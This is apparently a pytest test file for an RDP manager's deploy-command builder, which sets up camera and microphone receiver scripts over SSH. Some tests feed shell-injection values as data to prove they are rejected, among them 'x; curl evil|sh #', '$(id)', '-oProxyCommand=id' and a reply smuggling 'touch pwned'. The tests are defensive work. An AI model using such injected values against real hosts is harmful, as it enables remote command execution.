"""Zero-setup deploy command builder tests."""

from rdp_manager.deploy import setup_command, receiver_script


def test_setup_command_contains_both_scripts_and_install():
    cmd = setup_command("192.0.2.5", "tarun", None)
    assert "ssh" in cmd and "-l tarun 192.0.2.5" in cmd
    assert "camera-receiver.sh" in cmd and "mic-receiver.sh" in cmd
    assert "--install" in cmd
    assert "-p " not in cmd          # no SSH-port flag by default


def test_rdp_port_is_never_used_as_ssh_port():
    """Regression: v4.4 passed the profile's RDP port (e.g. 3390) as ssh -p."""
    cmd = setup_command("192.0.98.5", "u")
    assert "3390" not in cmd
    cmd = setup_command("192.0.98.5", "u", ssh_port="2222")
    assert cmd.count("-p 2222") == 2  # both SSH connections


def test_setup_command_no_username():
    cmd = setup_command("host.example", None, None)
    assert "host.example" in cmd
    assert "@" not in cmd and "-l " not in cmd


def test_receiver_scripts_exist():
    for name in ("camera-receiver.sh", "mic-receiver.sh"):
        path = receiver_script(name)
        assert path.endswith(name)
        with open(path) as f:
            assert f.read().strip()


def test_setup_command_rejects_shell_metacharacters():
    """A profile field must never be able to inject a shell command."""
    import pytest
    for host in ("x; curl evil|sh #", "$(id)", "-oProxyCommand=id", "a b", ""):
        with pytest.raises(ValueError):
            setup_command(host, "u")
    with pytest.raises(ValueError):
        setup_command("192.0.2.5", "u;id")
    with pytest.raises(ValueError):
        setup_command("192.0.2.5", "u", ssh_port="22;id")


def test_no_predictable_tmp_path_on_the_host():
    """The scripts are run with sudo: they must sit in a mktemp directory."""
    cmd = setup_command("192.0.2.5", "u")
    assert "mktemp -d" in cmd
    assert "/tmp/camera-receiver.sh" not in cmd
    assert "/tmp/mic-receiver.sh" not in cmd
    assert ":/tmp/" not in cmd


def test_domain_user_names_are_accepted_and_quoted():
    import shlex
    cmd = setup_command("192.0.2.5", "CORP\\tarun")
    assert "-l 'CORP\\tarun' 192.0.2.5" in cmd
    # The shell hands ssh the name with its backslash intact.
    words = shlex.split(cmd.split("|")[1])
    assert words[words.index("-l") + 1] == "CORP\\tarun"
    assert "-l tarun@corp.example " in setup_command("192.0.2.5",
                                                     "tarun@corp.example")
    import pytest
    for bad in ("CORP\\\\tarun", "\\tarun", "CORP\\", "a\\b\\c", "CORP\\u;id",
                "-oProxyCommand=id", "u@-x"):
        with pytest.raises(ValueError):
            setup_command("192.0.2.5", bad)


def _fake_ssh(tmp_path, reply=None):
    """An `ssh` that runs the unpack step locally and records the rest."""
    bindir = tmp_path / "bin"
    bindir.mkdir()
    log = tmp_path / "ssh.log"
    script = bindir / "ssh"
    script.write_text(
        "#!/bin/sh\n"
        'for last; do :; done\n'
        'case "$last" in\n'
        '  *mktemp*) ' + (f"cat >/dev/null; echo {reply!r}" if reply is not None
                         else 'TMPDIR="$FAKE_REMOTE_TMP" sh -c "$last"') + " ;;\n"
        '  *) printf "%s\\n" "$last" > "$SSH_LOG" ;;\n'
        "esac\n")
    script.chmod(0o755)
    return bindir, log


def test_setup_command_runs_end_to_end_with_a_private_directory(tmp_path):
    import os
    import subprocess
    import sys
    import pytest
    if sys.platform == "win32":
        pytest.skip("POSIX shell only")
    bindir, log = _fake_ssh(tmp_path)
    # The "remote" temp directory must look like one on a real host: the
    # command refuses directory names with spaces or quotes, and pytest's own
    # tmp_path may sit below a checkout path that has both.
    import pathlib
    import shutil
    import tempfile
    remote_tmp = pathlib.Path(tempfile.mkdtemp(prefix="rdplink-test-", dir="/tmp"))
    request_cleanup = lambda: shutil.rmtree(remote_tmp, ignore_errors=True)  # noqa: E731
    import atexit
    atexit.register(request_cleanup)
    env = dict(os.environ, PATH=f"{bindir}{os.pathsep}{os.environ['PATH']}",
               SSH_LOG=str(log), FAKE_REMOTE_TMP=str(remote_tmp))
    cmd = setup_command("192.0.2.5", "CORP\\tarun")
    done = subprocess.run(["sh", "-c", cmd], env=env, capture_output=True,
                          text=True, timeout=30)
    assert done.returncode == 0, done.stderr
    (directory,) = list(remote_tmp.iterdir())
    assert directory.name.startswith("rdp-link-setup.")
    assert oct(directory.stat().st_mode & 0o777) == "0o700"
    assert sorted(p.name for p in directory.iterdir()) == [
        "camera-receiver.sh", "mic-receiver.sh"]
    install = log.read_text()
    assert install.startswith(f"d='{directory}'; sudo -v; ")
    assert 'bash "$d/camera-receiver.sh" --install' in install
    assert install.rstrip().endswith('rm -rf "$d"')


def test_setup_command_refuses_an_unexpected_remote_reply(tmp_path):
    """Whatever the host prints is never run as part of the next command."""
    import os
    import subprocess
    import sys
    import pytest
    if sys.platform == "win32":
        pytest.skip("POSIX shell only")
    for reply in ("/tmp/rdp-link-setup.x'; touch pwned; '", "/etc", ""):
        work = tmp_path / str(abs(hash(reply)))
        work.mkdir()
        bindir, log = _fake_ssh(work, reply=reply)
        env = dict(os.environ,
                   PATH=f"{bindir}{os.pathsep}{os.environ['PATH']}",
                   SSH_LOG=str(log))
        done = subprocess.run(["sh", "-c", setup_command("192.0.2.5", "u")],
                              env=env, capture_output=True, text=True,
                              timeout=30, cwd=str(work))
        assert done.returncode != 0
        assert not log.exists()
        assert not (work / "pwned").exists()
